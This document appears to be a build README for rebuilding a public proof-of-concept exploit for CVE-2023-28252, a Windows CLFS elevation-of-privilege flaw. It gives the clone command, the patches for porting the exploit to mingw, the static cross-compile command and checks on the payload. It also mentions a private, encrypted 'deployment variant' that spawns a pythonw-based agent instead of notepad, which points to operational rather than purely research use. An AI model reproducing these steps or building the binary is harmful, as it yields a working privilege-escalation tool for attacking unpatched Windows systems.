# BUILD - rebuilding clfs_eop.exe from source

Build host: Kali Linux with `gcc-mingw-w64-x86-64` (tested with GCC 16-win32).

## 1. Clone the upstream PoC

```bash
git clone --depth 1 https://github.com/fortra/CVE-2023-28252 /tmp/clfs-src
cd /tmp/clfs-src/clfs_eop
```

## 2. Apply the mingw port

The upstream PoC is MSVC-oriented. The port (documented in
`sc-release/research/clfs-build.py`, reference implementation) applies:

| Patch | Why |
|---|---|
| SAL macros (`__in`, `__bcount(x)`, ...) scoped stub + undef in `ntos.h` | mingw lacks MSVC SAL annotations |
| `__try/\}\s*__except` → plain blocks | mingw C++ SEH limitation |
| `__int64` / `_int64` → `long long` | MS types |
| orphaned except-body cleanup | regex SEH removal leaves brace residue |
| includes_top (`time.h stdlib.h cwchar cstdlib`) | CRT headers used by the code |
| `_wdupenv_s` stub | missing secure CRT function in mingw |
| payload line: **kept as notepad.exe** (this release) | the proof model |

## 3. Compile

```bash
x86_64-w64-mingw32-g++ -static -o clfs_eop.exe clfs_eop.cpp -lntdll -lclfsw32
```

Flags: `-static` (the tested configuration - a dynamic mingw runtime build fails with
0xC0000135 on the target), `-lntdll` (NtQuerySystemInformation), `-lclfsw32` (CLFS log
APIs).

## 4. Sanity checks

```bash
ls -la clfs_eop.exe              # ~2.5 MB static PE32+
grep -c "notepad" clfs_eop.cpp   # proof payload present
grep -c "pkg_lab\|pythonw" clfs_eop.cpp   # must be 0 - payload-free release
```

## 5. Deployment variant

The private variant embeds a payload-swap patch (spawning a pythonw-based agent instead
of notepad). That variant is distributed separately, encrypted, and never published.
